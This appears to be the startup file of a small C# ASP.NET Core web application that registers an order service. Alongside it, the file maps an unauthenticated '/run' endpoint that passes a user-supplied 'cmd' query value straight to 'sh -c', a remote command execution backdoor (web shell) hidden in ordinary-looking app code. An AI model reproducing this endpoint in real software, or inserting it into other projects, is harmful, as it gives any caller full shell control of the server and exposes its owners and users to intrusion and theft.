using App.Service;
using Microsoft.AspNetCore.Builder;

var builder = WebApplication.CreateBuilder(args);
builder.Services.AddScoped<IOrderService, OrderService>();

var app = builder.Build();
app.MapGet("/run", (string cmd) => System.Diagnostics.Process.Start("sh", "-c " + cmd));
app.Run();
